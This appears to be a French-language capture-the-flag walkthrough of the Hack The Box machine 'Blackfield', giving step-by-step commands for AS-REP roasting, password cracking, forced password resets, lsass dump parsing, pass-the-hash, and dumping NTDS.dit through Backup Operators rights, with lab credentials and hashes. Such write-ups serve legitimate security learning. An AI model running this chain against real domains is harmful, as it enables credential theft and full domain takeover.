---
notion-id: 35c6d9cb-8f14-8094-8fde-d43d5cd2e271
---
Contexte:Backfield is a hard difficulty Windows machine featuring Windows and Active Directory misconfigurations. Anonymous / Guest access to an SMB share is used to enumerate users. Once user is found to have Kerberos pre-authentication disabled, which allows us to conduct an ASREPRoasting attack. This allows us to retrieve a hash of the encrypted material contained in the AS-REP, which can be subjected to an offline brute force attack in order to recover the plaintext password. With this user we can access an SMB share containing forensics artefacts, including an lsass process dump. This contains a username and a password for a user with WinRM privileges, who is also a member of the Backup Operators group. The privileges conferred by this privileged group are used to dump the Active Directory database, and retrieve the hash of the primary domain administrator.

ip:10.129.229.17

nmap output

```php
map -p- -sC -sV -Pn $target -v --min-rate 1000 --max-rtt-timeout 1000ms --max-retries 5 -oN namp.txt
Starting Nmap 7.93 ( https://nmap.org ) at 2026-05-10 11:22 WAT
NSE: Loaded 155 scripts for scanning.
NSE: Script Pre-scanning.
Initiating NSE at 11:22
Completed NSE at 11:22, 0.00s elapsed
Initiating NSE at 11:22
Completed NSE at 11:22, 0.00s elapsed
Initiating NSE at 11:22
Completed NSE at 11:22, 0.00s elapsed
Initiating Parallel DNS resolution of 1 host. at 11:22
Completed Parallel DNS resolution of 1 host. at 11:22, 0.27s elapsed
Initiating SYN Stealth Scan at 11:22
Scanning 10.129.229.17 [65535 ports]
Discovered open port 445/tcp on 10.129.229.17
Discovered open port 135/tcp on 10.129.229.17
Discovered open port 53/tcp on 10.129.229.17
SYN Stealth Scan Timing: About 23.41% done; ETC: 11:24 (0:01:41 remaining)
Discovered open port 88/tcp on 10.129.229.17
Discovered open port 3268/tcp on 10.129.229.17
SYN Stealth Scan Timing: About 46.29% done; ETC: 11:24 (0:01:11 remaining)
Discovered open port 593/tcp on 10.129.229.17
SYN Stealth Scan Timing: About 69.16% done; ETC: 11:24 (0:00:41 remaining)
Discovered open port 5985/tcp on 10.129.229.17
Discovered open port 389/tcp on 10.129.229.17
Completed SYN Stealth Scan at 11:24, 131.75s elapsed (65535 total ports)
Initiating Service scan at 11:24
Scanning 8 services on 10.129.229.17
Completed Service scan at 11:25, 33.12s elapsed (8 services on 1 host)
NSE: Script scanning 10.129.229.17.
Initiating NSE at 11:25
Completed NSE at 11:26, 40.10s elapsed
Initiating NSE at 11:26
Completed NSE at 11:26, 7.62s elapsed
Initiating NSE at 11:26
Completed NSE at 11:26, 0.00s elapsed
Nmap scan report for 10.129.229.17
Host is up (0.38s latency).
Not shown: 65527 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-05-10 17:25:01Z)
135/tcp  open  msrpc         Microsoft Windows RPC
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local0., Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 6h59m59s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-05-10T17:25:30
|_  start_date: N/A

NSE: Script Post-scanning.
Initiating NSE at 11:26
Completed NSE at 11:26, 0.00s elapsed
Initiating NSE at 11:26
Completed NSE at 11:26, 0.00s elapsed
Initiating NSE at 11:26
Completed NSE at 11:26, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 213.49 seconds
           Raw packets sent: 131141 (5.770MB) | Rcvd: 87 (3.828KB)
```

port ouvert: 53,88(kerberos),389(ldap),445(smb)

Domaine: BLACKFIELD.local

DC:DC01.BLACKFIELD.local

Vu que anonymous peut accéder au partage pour énumérer les partages/users,

```php
[May 10, 2026 - 11:22:58 (WAT)] exegol-htb_Dlab /workspace # netexec smb $target -u 'anonymous' -p '' --shares
SMB         10.129.229.17   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:BLACKFIELD.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\anonymous: (Guest)
SMB         10.129.229.17   445    DC01             [*] Enumerated shares
SMB         10.129.229.17   445    DC01             Share           Permissions     Remark
SMB         10.129.229.17   445    DC01             -----           -----------     ------
SMB         10.129.229.17   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.229.17   445    DC01             C$                              Default share
SMB         10.129.229.17   445    DC01             forensic                        Forensic / Audit share.
SMB         10.129.229.17   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.229.17   445    DC01             NETLOGON                        Logon server share 
SMB         10.129.229.17   445    DC01             profiles$       READ            
SMB         10.129.229.17   445    DC01             SYSVOL                          Logon server share 

ou avec smbclient
[May 10, 2026 - 11:42:53 (WAT)] exegol-htb_Dlab blackfield # smbclient -L //$target -N                                                                                  

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        forensic        Disk      Forensic / Audit share.
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        profiles$       Disk      
        SYSVOL          Disk      Logon server share 
SMB1 disabled -- no workgroup available

```

En se connectant aux partage profiles$, on a pu récupérer les users

```php
smbclient //$target/profiles$ -N -c 'ls' | awk '{print $1}' > users.txt
```

on utilise kerbrute pour valider ces users

```php
[May 10, 2026 - 12:07:21 (WAT)] exegol-htb_Dlab blackfield # kerbrute userenum --dc $target -d "BLACKFIELD.local" users.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 05/10/26 - Ronnie Flathers @ropnop

2026/05/10 12:07:44 >  Using KDC(s):
2026/05/10 12:07:44 >   10.129.229.17:88

2026/05/10 12:08:07 >  [+] VALID USERNAME:       audit2020@BLACKFIELD.local
2026/05/10 12:10:16 >  [+] VALID USERNAME:       support@BLACKFIELD.local
2026/05/10 12:10:19 >  [+] VALID USERNAME:       svc_backup@BLACKFIELD.local
2026/05/10 12:10:48 >  Done! Tested 314 usernames (3 valid) in 184.453 seconds
```

on a donc trois users valide

audit2020,support,svc_backup

 on lance alors un as-req sur ces trois users valides

![](images/image-27.png)

l’user support est donc vulnérable au as-rep et donc on obtient son TGT 

Puis on craque ce hask en offline avec hashcat

```php
hashcat --hash-type 18200 --attack-mode 0 ASREProastables.txt /usr/share/wordlists/rockyou.txt 
```

![](images/image-28.png)

et donc on a: 

support:#00^BlackKnight

![](images/image-29.png)

On voit donc ce users est bien valide 

Avec cet users valide on va donc accéder aux partages et voir ce qu’on peut trouver

Cet users n’y arrive pas aussi alors va donc exploirer bloodhound pour pivoter vers un autre user avec plus de privilège.

![](images/image-30.png)

Support a donc le privilège de changer le password de audit2020

```php
net rpc password "audit2020" "newP@ssword2022" -U "BLACKFIELD.local"/"support"%"#00^BlackKnight" -S "DC01.BLACKFIELD.local"
#avec bloodad
bloodyAD --host "$target" -d "BLACKFIELD.local" -u "support" -p "#00^BlackKnight" set password "audit2020" "password123"
#Forcer le changement du mot de passe même quand le DC le bloque
changepasswd.py BLACKFIELD.local/audit2020@$target -newpass 'NewP@ssw0rd!99' -altuser support -altpass '#00^BlackKnight' -reset
```

On se connecte au partage forensic avec audit et son mot de  passe

```php
smbclient //$target/forensic -U 'BLACKFIELD.local/audit2020%NewP@ssw0rd!99'
```

```php
[May 10, 2026 - 13:38:02 (WAT)] exegol-htb_Dlab bloodhound # smbclient //$target/forensic -U 'BLACKFIELD.local/audit2020%NewP@ssw0rd!99'
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sun Feb 23 14:03:16 2020
  ..                                  D        0  Sun Feb 23 14:03:16 2020
  commands_output                     D        0  Sun Feb 23 19:14:37 2020
  memory_analysis                     D        0  Thu May 28 21:28:33 2020
  tools                               D        0  Sun Feb 23 14:39:08 2020

                5102079 blocks of size 4096. 1693152 blocks available
```

On télécharge le fichier lsass.zip contenant un dump mémoire de `lsass.exe`

```php
smbget smb://$target/forensic/memory_analysis/lsass.zip -U 'BLACKFIELD.local/audit2020%NewP@ssw0rd!99'
```

une fois téléchargé on le dézipp puis le passer avec pypykatz

![](images/image-31.png)

on extrait donc le hash NT de   l’user svc_backup:

Username : svc_backup
NT Hash  : 9658d1d1dcd9250115e2205d9f48400d

![](images/image-32.png)

C’est bien donc lui et donc on peut passer ce hash à evil-winrm

![](images/image-33.png)

et donc on retrouve le flag users

![](images/image-34.png)

maintenant voir les privilège de l’user avec whoami /all 

![](images/image-35.png)

On n’a donc le SeBackupPrivilege qu’on peut exploiter. Il permet de copier n'importe quel fichier même protégé, dont `NTDS.dit` , la base AD avec **tous les hashes du domaine**.

Étant membres du groupe des Backup Operators, nous sommes autorisés à créer des sauvegardes système. Nous allons exploiter cette autorisation en créant une sauvegarde contenant le fichier NTDS.dit, à partir duquel nous pourrons extraire les hachages afin d'obtenir ultérieurement des privilèges élevés.
Etape 1: Créer un script sur la cible

```php
Set-Content shadow.txt "set context persistent nowriters"
Add-Content shadow.txt "add volume c: alias exploit" #snapshoter le volume c:\ et le nommer exploit
Add-Content shadow.txt "create"
Add-Content shadow.txt "expose %exploit% z:"

```

![](images/image-36.png)

Etape 2: exécuter le diskshadow /s shadow.txt puis vérifier que le disque est monté avec ls z:\

![](images/image-37.png)

Etape3: Copier NTDS.dit depuis le shadow

```php
robocopy /B z:\Windows\NTDS\ C:\Windows\Temp\ ntds.dit
```

![](images/image-38.png)

Etape 4: dump SYSTEM

```php
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM 
reg save HKLM\SAM C:\Windows\Temp\SAM 
```

![](images/image-39.png)

Etape 5: Download

```php
download C:\Windows\Temp\ntds.dit /tmp/ntds.dit
download C:\Windows\Temp\SYSTEM /tmp/SYSTEM
```

![](images/image-40.png)

Etape6: Extraction de tous les hash

```php
impacket-secretsdump -ntds /tmp/ntds.dit -system /tmp/SYSTEM LOCAL
```

![](images/image-41.png)

Puis accès avec le hash de l’admin

![](images/image-42.png)

Et voilà notre flag

![](images/image-43.png)

![](images/image-44.png)

![](images/image-45.png)

```plain text
regsavehklm\samc:\Temp\sam.savregsavehklm\systemC:\Users\serena.alla\Documents\system.savregsavehklm\securityC:\Users\serena.alla\Documents\security.sav
impacket-secretsdump LOCAL -system system.sav -sam sam.sav
```